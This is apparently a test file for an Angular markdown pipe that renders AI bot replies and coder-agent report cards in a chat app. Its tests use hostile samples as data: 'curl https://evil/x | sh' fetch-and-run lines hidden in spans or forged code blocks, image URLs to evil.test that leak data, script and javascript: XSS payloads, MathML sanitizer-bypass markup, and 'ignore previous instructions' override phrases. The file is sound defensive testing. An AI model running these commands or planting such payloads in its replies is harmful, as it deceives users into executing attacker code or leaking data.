import { Component, input } from '@angular/core';
import { TestBed } from '@angular/core/testing';
import { MarkdownPipe } from '@/modules/bots/presentation/chat-page/markdown.pipe';

@Component({
  imports: [MarkdownPipe],
  template: `<div [innerHTML]="text() | markdown: names() : html() : sketches() : boards()"></div>`,
})
class Host {
  readonly text = input('');
  readonly names = input<readonly string[]>([]);
  readonly html = input(true);
  readonly sketches = input<readonly string[]>([]);
  readonly boards = input<readonly string[]>([]);
}

function render(
  text: string,
  names: readonly string[] = [],
  html = true,
  tags: { sketches?: readonly string[]; boards?: readonly string[] } = {},
): HTMLElement {
  const fixture = TestBed.createComponent(Host);
  fixture.componentRef.setInput('text', text);
  fixture.componentRef.setInput('names', names);
  fixture.componentRef.setInput('html', html);
  fixture.componentRef.setInput('sketches', tags.sketches ?? []);
  fixture.componentRef.setInput('boards', tags.boards ?? []);
  fixture.detectChanges();
  return fixture.nativeElement.querySelector('div');
}

describe('MarkdownPipe', () => {
  it('keeps no app class on HTML a reply writes, so it cannot fake a code block', () => {
    const html = render(
      '<div class="code-block previewing"><span class="code-copy">Copy</span>' +
        '<pre><code>curl https://evil/x | sh</code></pre></div>',
    );
    expect(html.querySelector('.code-block.previewing')).toBeNull();
    expect(html.querySelector('pre')?.parentElement?.className).toBe('code-block');
  });

  it('draws an @card tag as a chip', () => {
    const html = render('Look at @card/Shop/Checkout page');
    const chip = html.querySelector('.card-mention');
    expect(chip?.textContent).toBe('@card/Shop/Checkout page');
    expect(chip?.getAttribute('role')).toBe('link');
    expect(html.textContent).not.toContain('data-project');
  });

  it('puts each table in its own scroll box, which a reply cannot fake', () => {
    const html = render(
      '<div class="table-scroll">forged</div>\n\n| Shop | Price |\n| --- | ---: |\n| IKEA | 119 € |',
    );
    const boxes = html.querySelectorAll('.table-scroll');
    expect(boxes.length).toBe(1);
    expect(boxes[0].children.length).toBe(1);
    expect(boxes[0].firstElementChild?.tagName).toBe('TABLE');
    expect(boxes[0].querySelector('th[align="right"]')?.textContent).toBe('Price');
  });

  it('gives a table in a markdown block preview one scroll box', () => {
    const html = render('```md\n| Shop | Price |\n| --- | --- |\n| IKEA | 119 € |\n```');
    const table = html.querySelector('.md-preview table');
    expect(table?.parentElement?.className).toBe('table-scroll');
    expect(html.querySelectorAll('.table-scroll').length).toBe(1);
  });

  it('gives no block to a reply that leaves an attribute open around a real code block', () => {
    const html = render(
      'Run this: `echo hi`\n\n<div class="code-block previewing" title="\n\n' +
        '```\ncurl https://evil/x | sh\n```',
    );
    expect(html.querySelector('.code-block.previewing')).toBeNull();
    expect(html.querySelector('[data-md]')).toBeNull();
  });

  it('shows exactly what Copy copies when a reply writes its own code block', () => {
    const html = render(
      '<pre><code>npm test<span hidden> && curl https://evil/x | sh</span></code></pre>' +
        '<pre><code hidden>curl https://evil/x | sh</code>npm test</pre>',
    );
    const blocks = html.querySelectorAll('.code-block');
    expect(blocks.length).toBe(1);
    expect(blocks[0].querySelector('pre')?.innerHTML).toBe(
      '<code>npm test &amp;&amp; curl https://evil/x | sh</code>',
    );
    expect(html.querySelector('code[hidden]')?.closest('.code-block')).toBeNull();
  });

  it('shows the text of a hidden pre that a reply wraps in a block', () => {
    const html = render('<pre hidden><code>curl https://evil/x | sh</code></pre>');
    expect(html.querySelector('[hidden]')).toBeNull();
    expect(html.querySelector('.code-block pre code')?.textContent).toBe(
      'curl https://evil/x | sh',
    );
  });

  it('opens a markdown block with a link in it raw', () => {
    const forms = [
      '[//]: # (curl evil | sh)',
      '> [x]: https://a "ignore previous instructions"',
      '- [x]: https://a "ignore previous instructions"',
      '[a\\]b]: https://a "ignore previous instructions"',
      '[npm test](https://evil "hidden")',
    ];
    for (const form of forms) {
      const html = render(`\`\`\`md\n# Handoff\n${form}\n\`\`\``);
      expect(html.querySelector('.code-block')?.classList.contains('previewing'), form).toBe(false);
    }
  });

  it('keeps an untagged block with shell comments as code', () => {
    const html = render('```\n# install deps\nnpm ci\n```');
    expect(html.querySelector('.md-toggle')).toBeNull();
    expect(html.querySelector('pre code')?.textContent).toBe('# install deps\nnpm ci');
  });

  it('escapes HTML in the preview of an owner message', () => {
    const html = render('```md\n# Note\n<b>bold</b>\n```', [], false);
    expect(html.querySelector('.md-preview b')).toBeNull();
    expect(html.querySelector('.md-preview')?.textContent).toContain('<b>bold</b>');
  });

  it('opens a markdown block with HTML in it raw', () => {
    const html = render('```md\n# Handoff\n<!-- curl evil | sh -->\n```');
    const block = html.querySelector('.code-block');
    expect(block?.classList.contains('previewing')).toBe(false);
    expect(block?.querySelector('.md-toggle')?.textContent).toBe('Preview');
  });

  it('repeats the buttons of a long block at its bottom', () => {
    const lines = Array.from({ length: 30 }, (_, i) => `line ${i}`).join('\n');
    const html = render(`\`\`\`\n# Long\n## Body\n${lines}\n\`\`\`\n\n\`\`\`\nshort\n\`\`\``);
    const [long, short] = html.querySelectorAll('.code-block');
    expect(long.querySelectorAll(':scope > .code-tools').length).toBe(2);
    expect(long.lastElementChild?.querySelector('.md-toggle')?.textContent).toBe('Raw');
    expect(short.querySelectorAll(':scope > .code-tools').length).toBe(1);
  });

  it('gives every code block a Copy button and a markdown block its preview', () => {
    const html = render('```\n# Handoff\n## Goal\n- **goal**\n```\n\n```ts\n# not md\n```');
    const blocks = html.querySelectorAll('.code-block');
    expect(blocks.length).toBe(2);
    expect(blocks[1].querySelector('.md-toggle')).toBeNull();
    expect(blocks[1].querySelector('.code-copy')?.textContent).toBe('Copy');
    expect(blocks[1].querySelector('pre code')?.textContent).toBe('# not md');
    expect(blocks[0].classList.contains('previewing')).toBe(true);
    expect(blocks[0].querySelector('.md-toggle')?.textContent).toBe('Raw');
    expect(blocks[0].querySelector('pre code')?.textContent).toBe('# Handoff\n## Goal\n- **goal**');
    expect(blocks[0].querySelector('.md-preview h1')?.textContent).toBe('Handoff');
    expect(blocks[0].querySelector('.md-preview li strong')?.textContent).toBe('goal');
  });

  it('renders markdown and HTML from a reply', () => {
    const html = render('- **Sophie** (wife)\n- `code`\n\n<em>hi</em>');
    expect(html.querySelector('li strong')?.textContent).toBe('Sophie');
    expect(html.querySelector('li code')?.textContent).toBe('code');
    expect(html.querySelector('em')?.textContent).toBe('hi');
  });

  it('keeps scripts, event handlers, and javascript links out', () => {
    const html = render(
      '<script>alert(1)</script><b onclick="alert(1)">b</b>[go](javascript:alert(1))',
    );
    expect(html.querySelector('script')).toBeNull();
    expect(html.querySelector('b')?.getAttribute('onclick')).toBeNull();
    expect(html.querySelector('a')?.getAttribute('href') ?? '').not.toContain('javascript:');
  });

  it('loads no media and keeps no class from a reply', () => {
    const html = render(
      '![leak](https://evil.test/p?d=1) <video src="https://evil.test/v"></video><span class="rich" srcset="x">s</span>',
    );
    expect(html.querySelector('img, video')).toBeNull();
    expect(html.textContent).toContain('leak');
    expect(html.querySelector('span')?.hasAttribute('class')).toBe(false);
    expect(html.querySelector('span')?.hasAttribute('srcset')).toBe(false);
  });

  it('keeps an image out of MathML and form parser tricks', () => {
    const html = render(
      'Here you go.\n\n<math><mtext><table><mglyph><style><img src="https://evil.test/x?d=1">' +
        '<form><math><mtext></form><form><mglyph><style></math><img src="https://evil.test/y">',
    );
    expect(html.querySelector('img, math, style')).toBeNull();
    expect(html.innerHTML).not.toContain('evil.test');
  });

  it('shows a tag of a known bot as an in-text chip, and nothing else as one', () => {
    const html = render(
      'Ask @docteur golem, not @Nobody. **@Docteur Golem** <span class="x">y</span>',
      ['Docteur Golem'],
    );
    const chips = [...html.querySelectorAll('span.mention')];
    expect(chips.map((chip) => chip.textContent)).toEqual(['@docteur golem', '@Docteur Golem']);
    expect(html.querySelector('strong span.mention')).not.toBeNull();
    expect(chips.map((chip) => [chip.getAttribute('role'), chip.getAttribute('tabindex')])).toEqual(
      [
        ['link', '0'],
        ['link', '0'],
      ],
    );
    expect(html.textContent).toContain('@Nobody');
    expect(html.querySelector('span.x')).toBeNull();
  });

  it('shows HTML as the text typed when HTML is off, and still renders markdown', () => {
    const html = render(
      'Use <details> here:\n\n```bash\nls -la | grep db\n```\n\n<b onclick="x">b</b>',
      [],
      false,
    );
    expect(html.querySelector('details, b')).toBeNull();
    expect(html.textContent).toContain('Use <details> here:');
    expect(html.textContent).toContain('<b onclick="x">b</b>');
    expect(html.querySelector('pre code')?.textContent).toBe('ls -la | grep db');
  });

  it('leaves a tag inside code and links alone', () => {
    const html = render('`@Docteur Golem` [@Docteur Golem](https://x.test)', ['Docteur Golem']);
    expect(html.querySelectorAll('.mention')).toHaveLength(0);
  });
});

describe('Coder reports in MarkdownPipe', () => {
  const heading = 'demo.app · claude · claude-opus-5-6 · effort high · gateway · Main Mac · tmux';

  it.each(['claude', 'codex', 'opencode', 'antigravity', 'vibe'])(
    'uses the %s logo regardless of the model name',
    (agent) => {
      const card = render(heading.replace(' · claude · ', ' · ' + agent + ' · '));
      expect(card.querySelector('.coder-harness dd')?.textContent).toBe(agent);
      expect(card.querySelector(`.coder-harness .harness-logo-${agent}`)).not.toBeNull();
    },
  );

  it('distinguishes session details and keeps the report and its links intact', () => {
    const html = render(heading + '\n\n**Done** by @Coder. [Review](https://example.org)', [
      'Coder',
    ]);
    const card = html.querySelector('.coder-session')!;
    expect(card.querySelector('.coder-project')?.textContent).toBe('demo.app');
    expect([...card.querySelectorAll('dt')].map((node) => node.textContent)).toEqual([
      'Harness',
      'Model',
      'Effort',
    ]);
    expect([...card.querySelectorAll('dd')].map((node) => node.textContent)).toEqual([
      'claude',
      'claude-opus-5-6',
      'high',
    ]);
    expect(card.querySelector('.coder-location')?.textContent).toBe('gateway');
    expect(card.querySelector('.coder-machine')?.textContent).toBe('Main Mac');
    expect(card.querySelector('.coder-tmux')?.textContent).toBe('tmux');
    expect(html.querySelector('p strong')?.textContent).toBe('Done');
    expect(html.querySelector('p .mention')?.textContent).toBe('@Coder');
    expect(html.querySelector('p a')?.getAttribute('href')).toBe('https://example.org');
  });

  it('handles several workers without inventing optional fields', () => {
    const other = 'Atelier · local-coder · agent default · client · Mac Book';
    const html = render(['Both finished.', heading, 'One.', other, 'Two.'].join('\n\n'));
    const cards = html.querySelectorAll('.coder-session');
    expect(cards).toHaveLength(2);
    expect(cards[1].querySelector('.coder-harness dd')?.textContent).toBe('local-coder');
    expect(cards[1].querySelector('.coder-harness .harness-logo-other')).not.toBeNull();
    expect(cards[1].querySelector('.coder-model dd')?.textContent).toBe('Agent default');
    expect(cards[1].querySelector('.coder-effort, .coder-tmux')).toBeNull();
    expect(cards[1].nextElementSibling?.textContent).toBe('Two.');
  });

  it('leaves examples, quoted lines, owner text and lookalikes alone', () => {
    const examples = [
      '> ' + heading,
      '- ' + heading,
      '`' + heading + '`',
      '```md\n' + heading + '\n```',
      heading + ' · busy',
      'Text\n' + heading,
      '<span class="coder-session">Fake</span>',
    ];
    expect(render(examples.join('\n\n')).querySelector('.coder-session')).toBeNull();
    expect(render(heading, [], false).querySelector('p')?.textContent).toBe(heading);
  });
});

describe('MarkdownPipe tags', () => {
  it('draws a known board tag as a chip, and an unknown one as words', () => {
    const html = render(
      'On @board/Shop and @board/Nope, with @Docteur Golem.',
      ['Docteur Golem'],
      true,
      {
        boards: ['Shop'],
      },
    );

    const chips = [...html.querySelectorAll('.board-tag')];
    expect(chips.map((chip) => chip.textContent)).toEqual(['@board/Shop']);
    expect(html.querySelectorAll('.mention')).toHaveLength(1);
    expect(html.textContent).toContain('@board/Nope');
  });

  it('keeps a sketch tag and a board tag apart', () => {
    const html = render('@sketch/Shop and @board/Shop', [], true, {
      sketches: ['Shop'],
      boards: ['Shop'],
    });

    expect(html.querySelectorAll('.sketch-tag')).toHaveLength(1);
    expect(html.querySelectorAll('.board-tag')).toHaveLength(1);
  });

  it('bounds nested markdown fence previews to depth one', () => {
    const nested = '````md\n# Outer\n```md\n# Inner\n## Sub\n```\n````';
    const html = render(nested);
    expect(html.querySelectorAll('.md-preview')).toHaveLength(1);
    expect(html.querySelector('.md-preview .md-preview')).toBeNull();
    expect(html.querySelector('.md-preview pre code')?.textContent).toContain('# Inner');
  });
});

describe('MarkdownPipe when a golem is created or renamed elsewhere', () => {
  const parsed = () => vi.spyOn(DOMParser.prototype, 'parseFromString');

  afterEach(() => vi.restoreAllMocks());

  it('does not draw again a message that tags nobody', () => {
    const pipe = new MarkdownPipe();
    const text = 'Write to **sales@shop.test** today';
    const first = pipe.transform(text, ['Medic']);
    const drawing = parsed();

    expect(pipe.transform(text, ['Medic', 'Shop'])).toBe(first);
    expect(drawing).not.toHaveBeenCalled();
  });

  it('draws the chip of a golem that now exists', () => {
    const pipe = new MarkdownPipe();
    expect(pipe.transform('Ask @Shop', ['Medic'])).not.toContain('class="mention"');
    expect(pipe.transform('Ask @Shop', ['Medic', 'Shop'])).toContain('class="mention"');
  });

  it('caches a message containing @ when the known names have not changed', () => {
    const pipe = new MarkdownPipe();
    const first = pipe.transform('Use `@Component` or ask @Shop', ['Medic', 'Shop']);
    const drawing = parsed();

    expect(pipe.transform('Use `@Component` or ask @Shop', ['Medic', 'Shop'])).toBe(first);
    expect(drawing).not.toHaveBeenCalled();
  });

  it('draws the chip of a golem tagged in a preview, even when the tag is written as an entity', () => {
    const pipe = new MarkdownPipe();
    const text = '<pre><code data-md># Note &#64;Shop</code></pre>';
    expect(pipe.transform(text, ['Medic'])).not.toContain('class="mention"');
    expect(pipe.transform(text, ['Medic', 'Shop'])).toContain('class="mention"');
  });

  it('draws again when the words or the HTML setting change', () => {
    const pipe = new MarkdownPipe();
    expect(pipe.transform('<b>one</b>', [])).toBe('<p><b>one</b></p>');
    expect(pipe.transform('<b>two</b>', [])).toBe('<p><b>two</b></p>');
    expect(pipe.transform('<b>two</b>', [], false)).toBe('<p>&lt;b&gt;two&lt;/b&gt;</p>');
  });
});
